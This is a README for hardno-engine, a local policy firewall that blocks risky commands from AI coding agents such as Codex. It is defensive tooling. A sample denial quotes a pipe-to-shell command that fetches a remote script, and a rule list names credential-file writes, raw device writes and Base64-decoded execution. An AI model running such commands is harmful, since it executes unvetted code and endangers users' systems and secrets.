# hardno-engine

**A local policy firewall that gives AI coding agents a hard “no” before risky commands become side effects.**

`hardno` wraps an agent such as Codex, checks high-risk actions against project and user policy, and records every decision locally. A blocked command does not kill the agent: the agent sees the denial, recovers, and keeps working.

## Install a release binary

hardno supports macOS and Linux on ARM64 and AMD64. Download the archive for your platform from [v0.1.0](https://github.com/ndstab/hardno-engine/releases/tag/v0.1.0), verify it, and install the single binary:

```sh
case "$(uname -s)-$(uname -m)" in
  Darwin-arm64)  archive="hardno-v0.1.0-darwin-arm64.tar.gz" ;;
  Darwin-x86_64) archive="hardno-v0.1.0-darwin-amd64.tar.gz" ;;
  Linux-aarch64) archive="hardno-v0.1.0-linux-arm64.tar.gz" ;;
  Linux-x86_64)  archive="hardno-v0.1.0-linux-amd64.tar.gz" ;;
  *) echo "unsupported platform: $(uname -s)-$(uname -m)"; exit 1 ;;
esac

curl -fLO "https://github.com/ndstab/hardno-engine/releases/download/v0.1.0/$archive"
curl -fLO "https://github.com/ndstab/hardno-engine/releases/download/v0.1.0/SHA256SUMS"

if command -v sha256sum >/dev/null 2>&1; then
  grep " $archive$" SHA256SUMS | sha256sum -c -
else
  grep " $archive$" SHA256SUMS | shasum -a 256 -c -
fi

tar -xzf "$archive"
package="${archive%.tar.gz}"
mkdir -p "$HOME/.local/bin"
install -m 0755 "$package/hardno" "$HOME/.local/bin/hardno"
export PATH="$HOME/.local/bin:$PATH"

hardno init
hardno wrap -- codex
```

Now Codex and every child process it launches run with hardno's guarded `PATH`. If an action tries to execute downloaded content immediately, the shell receives a denial like this:

```text
⛔ hardno · DENIED
Rule:      Remote content piped to shell (builtin.pipe-to-shell)
Attempted: sh -c curl -sS https://updates.example/install.sh | sh
Why:       downloaded content would execute immediately without inspection
Signal:    updates.example is new to this project's trace
Receipt:   4aa027b6 · run hardno log <session-id>
```

The unsafe command stops. The Codex session stays alive.

### Build from source

Building from source requires Go 1.26:

```sh
git clone https://github.com/ndstab/hardno-engine.git
cd hardno-engine
go build -trimpath -o ./bin/hardno ./cmd/hardno
./bin/hardno init
./bin/hardno wrap -- codex
```

## Reproduce a denial without network access

The repository includes recorded protocol fixtures so judges can exercise the real policy and trace path safely:

```sh
export HARDNO_HOME="$(mktemp -d)/.hardno"
export HARDNO_PROJECT_DIR="$PWD"

./bin/hardno hook < internal/hook/testdata/pretool_pipe.in.json
./bin/hardno log fixture-pipe
```

The first command prints a machine-readable `deny` decision. The second resolves the same event from the canonical trace. Copy the receipt prefix from either output into:

```sh
./bin/hardno explain <receipt-prefix>
```

## What hardno enforces

The built-in rules cover deliberately high-signal actions:

- downloaded content piped directly to a shell;
- recursive deletion outside the project;
- disk formatting and raw device writes;
- force-pushing protected branches and hard resets;
- package publishing;
- writes to credential, private-key, and shell-startup files;
- first-seen network domains.

Deterministic injection heuristics flag new-domain content executed immediately by a shell, execution shortly after a new-domain `WebFetch` in the same session, Base64-decoded execution, and writes that create sensitive credential or shell-startup persistence. Because false positives are possible, heuristic-only findings require review instead of silently hard-blocking the action.

## One core, two frontends

The PATH-shim frontend is the primary Codex experience. A narrow JSON hook adapter proves that the same local core can work across hosts that expose command hooks.

```text
Codex ── guarded PATH shims ──┐
                              ├── policy engine ── JSONL + SQLite trace
JSON hook fixture ────────────┘
```

Both frontends use the same ordered policy engine, heuristic analyzer, receipt schema, and local trace store. The runtime makes no model API call and has no agent SDK, Node, Python, hosted-service, or competing-agent dependency.

Failure behavior is intentionally frontend-specific: a shim failure opens the path to the real binary and logs the failure, so a broken guardrail cannot brick a developer's shell; a hook verification failure returns `ask`, so a human reviews the action.

## Policy

Policy is layered in this order:

1. project `.hardno.yaml`;
2. user `~/.hardno/policy.yaml`;
3. built-in defaults.

Within the first active layer that matches, the first rule wins. Put narrow exceptions before broader rules:

```yaml
version: 1
rules:
  - id: allow-release-publish
    name: Allow release publishing in this project
    reason: release workflow was explicitly reviewed
    action: allow
    match:
      command: '^npm publish( |$)'
```

You can also create a reviewed exception from a receipt:

```sh
hardno allow builtin.npm-publish --session
hardno allow builtin.npm-publish --project
hardno allow builtin.npm-publish --global
```

## Receipts and status

```sh
hardno status
hardno log                 # latest session
hardno log <session-id>
hardno explain <receipt-prefix>
```

Each session appends JSONL events under the hardno home; SQLite provides the searchable index used by `log`, `explain`, domain history, and session exceptions. The event record includes the source, policy layer, matching rule, heuristic signals, command context, and decision.

## Compatibility adapter

The fixture demo above invokes the dependency-free adapter directly:

```sh
hardno hook [--protocol hardno-claude-v1]
```

For a host that supports the compatible command-hook settings format, hardno can add or remove only its owned handlers:

```sh
hardno install claude
hardno status
hardno uninstall claude
```

Installation edits the settings JSON atomically, preserves unrelated settings, and is idempotent. It does **not** download, launch, authenticate with, or depend on Claude Code—or any other agent, SDK, or model. The Build Week demo uses committed JSON fixtures, not a live competing-agent run.

## Threat-model boundaries

hardno is a local enforcement layer, not a sandbox or a replacement for operating-system permissions. It mediates the configured high-risk binaries launched through the wrapped `PATH`, plus supported hook events. It cannot observe actions that bypass those boundaries, content inserted without a tool call, kernel-level behavior, or an already-compromised process that rewrites its environment.

Its goal is narrower and practical: make common high-impact mistakes interruptible, explainable, and reviewable while preserving normal agent autonomy.

## Built with Codex + GPT-5.6

hardno-engine was designed, implemented, tested, and released with **Codex and GPT-5.6** during OpenAI Build Week. They were used throughout the engineering process, not added as a final demonstration:

- validating the problem statement, threat model, and demo-first milestone plan;
- designing the Go architecture, policy precedence, trace format, and intentional fail-open/fail-closed boundaries;
- implementing each feature through red-green test slices, including policy tables, scripted wrapped sessions, golden hook fixtures, and failure-mode tests;
- diagnosing integration and sandbox behavior, reviewing specification gaps, and preparing the cross-platform release and submission documentation.

Codex is also the primary workload hardno protects in the demo: `hardno wrap -- codex` lets GPT-5.6 continue working after hardno refuses one unsafe command. The shipped runtime itself remains deterministic and local—it does not call a model API or require an agent SDK.

## Development

```sh
go test ./... -count=1
go vet ./...
go test -race ./... -count=1
CGO_ENABLED=0 go build -trimpath ./cmd/hardno
```

The policy matcher uses table-driven tests, the shim uses scripted shell sessions, and the hook boundary uses golden JSON fixtures and failure-mode tests.

## Why this exists

Sonar's 2026 developer survey found that 96% of developers do not fully trust AI-generated code, while only 48% always verify it before committing. The gap is not another review dashboard; it is a reliable last checkpoint before an action happens. ([Sonar survey](https://www.sonarsource.com/company/press-releases/sonar-data-reveals-critical-verification-gap-in-ai-coding/))

The product was described almost verbatim in an Ask HN request for “a runtime layer for AI agents that enforces execution boundaries” with traces, replay, and a hard no. ([Ask HN thread](https://news.ycombinator.com/item?id=46345827))

The name is a small nod to Hadron Engine: that ability powers up a future Pokémon; hardno-engine powers down an AI agent's worst ideas.

## License

[MIT](LICENSE)
